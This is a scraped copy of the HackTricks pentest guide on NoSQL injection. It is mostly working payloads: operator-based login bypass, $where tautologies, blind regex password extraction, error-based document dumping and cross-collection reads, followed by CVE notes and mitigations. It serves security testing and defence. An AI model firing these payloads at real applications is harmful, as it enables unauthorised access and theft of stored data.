---
title: "NoSQL injection (pentest guide)"
author: HackTricks (carlospolop)
url: https://hacktricks.wiki/en/pentesting-web/nosql-injection.html
date_scraped: 2026-11-28
platform: other
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below (nav/sponsor boilerplate stripped). Candidate #06. Payload arsenal + advanced techniques. -->

# HackTricks NoSQL injection

**PHP array trick:** a client turns `parameter=foo` into `parameter[arrName]=foo` to submit an array (the basis of bracket-notation operator injection).

## Operator-injection payloads (URL bracket notation)
```
username[$ne]=1&password[$ne]=1            # not equals
username[$regex]=^adm&password[$ne]=1      # regex (brute a param)
username[$regex]=.{25}&pass[$ne]=1         # regex to find a value's length
username[$eq]=admin&password[$ne]=1        # equals
username[$ne]=admin&pass[$lt]=s            # less than (brute to find more users)
username[$ne]=admin&pass[$gt]=s            # greater than
username[$nin][admin]=admin&username[$nin][test]=test&pass[$ne]=7  # not in array
```
Auth bypass (URL + JSON):
```
username[$ne]=toto&password[$ne]=toto
username[$regex]=.*&password[$regex]=.*
username[$exists]=true&password[$exists]=true
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": undefined}, "password": {"$gt": undefined}}
```

## Syntax injection / tautology (`$where` string concat)
`query = { $where: `this.username == '${username}'` }` -> input `admin' || 'a'=='a` makes a tautology. MongoDB variants (analogous to SQL `' or 1=1-- -`): `' || 1==1//`, `' || 1==1%00`, `admin' || 'a'=='a`. Truthy + poison-null-byte to kill trailing clauses: `' || 1 || 'x`, `' || 1%00`. (For JS injection OUTSIDE MongoDB - `eval`/`new Function`/`vm` in Node - see server-side JS injection.)

## Blind $regex extraction
Length then chars:
```
username[$ne]=toto&password[$regex]=.{1}   # true if length==1
...password[$regex]=a.{2} / b.{2} / ...    # brute each char
{"username":{"$eq":"admin"},"password":{"$regex":"^m"}} -> ^md -> ^mdp
```
$where char match: `admin' && this.password && this.password.match(/^a.*$/)%00` ... until `/^duvj78i3u$/` found.

## $func / $lookup / aggregation
- **`$func` (MongoLite / Cockpit CMS):** `"user":{"$func": "var_dump"}` -> arbitrary function execution -> RCE (PT SWARM Cockpit CMS report).
- **`$lookup` (cross-collection, only when `aggregate()` is used, not `find`/`findOne`):** read a DIFFERENT collection:
```json
[{"$lookup":{"from":"users","as":"resultado","pipeline":[{"$match":{"password":{"$regex":"^.*"}}}]}}]
```

## Error-based exfil via `$where` (SensePost technique)
Inject `throw new Error(JSON.stringify(this))` to dump full documents through server-side JS errors (needs the app to leak DB errors):
```json
{ "$where": "this.username='bob' && this.password=='pwd'; throw new Error(JSON.stringify(this));" }
```
Paginate when only the first failing doc leaks (compare against the last leaked `_id`):
```json
{ "$where": "if (this._id > '66d5ef7d01c52a87f75e739c') { throw new Error(JSON.stringify(this)) }" }
```

## Raw JSON filter injection - duplicate-key last-wins
When the app builds the Mongo filter as a STRING before parsing (not a structured object), inject to neutralize surrounding conditions. Duplicate keys override earlier constraints on last-key-wins parsers:
```
// injected <input> value:  ","username":{"$ne":""},"$comment":"dup-key
{"username":"","username":{"$ne":""},"$comment":"dup-key","role":"user"}
```
Parser-dependent; only when JSON is assembled by concatenation/interpolation, NOT when kept as a structured object end-to-end.

## Other engines / layers
- **Elasticsearch:** user text inside a Lucene `query_string` query -> field clauses, boolean operators, wildcards injectable.
- **Rocket.Chat Meteor (CVE-2023-28359, <=6.0.0):** `listEmojiCustom` forwarded a user selector straight to `find()`; `{"$where":"sleep(2000)||true"}` = unauth timing oracle to exfil docs. Fixed 6.0.1 by validating selector shape + stripping operators.
- **Mongoose ORM (`populate({match})`):** forwarding attacker objects into `populate({path,match:req.query.author})` allows `$where` injection. CVE-2024-53900 (top-level), CVE-2025-23061 (bypass: `$where` nested under `$or`). Fix: allow-list + scalar mapping; `mongoose.set('sanitizeFilter', true)` wraps nested operator objects in `$eq` (safety net, not a replacement).
- **GraphQL:** resolver forwarding `args.filter` straight into `collection.find()` is vulnerable; variables `{ "f": { "$ne": {} } }`.

## Mitigations
1. Strip/reject keys starting with `$`; sanitize `req.body`/`req.query`/`req.params` before the ORM. Use `key.startsWith('$')`, NOT a regex (a `/^$/` regex matches end-of-string, not a literal `$` - see Rocket.Chat CVE-2021-22910).
2. Disable server-side JS on self-hosted MongoDB (`--noscripting` / `security.javascriptEnabled: false`) -> removes `$where` JS sinks.
3. Prefer `$expr` + typed query builders over `$where`.
4. Validate types early (Joi/Ajv/Zod); disallow arrays/objects where scalars are expected (stops `[$ne]`).
5. GraphQL: translate filter args through an allow-list; never spread untrusted objects into filters.

## Tooling
nosqlmap-style enumeration scripts (Python `$regex` char-by-char via status-302 differential); an0nlk/Nosql-MongoDB-injection, C4l1b4n/NoSQL-Attack-Suite, Charlie-belmer/nosqli, cr0hn/nosqlinjection_wordlists (mongodb_nosqli.txt).
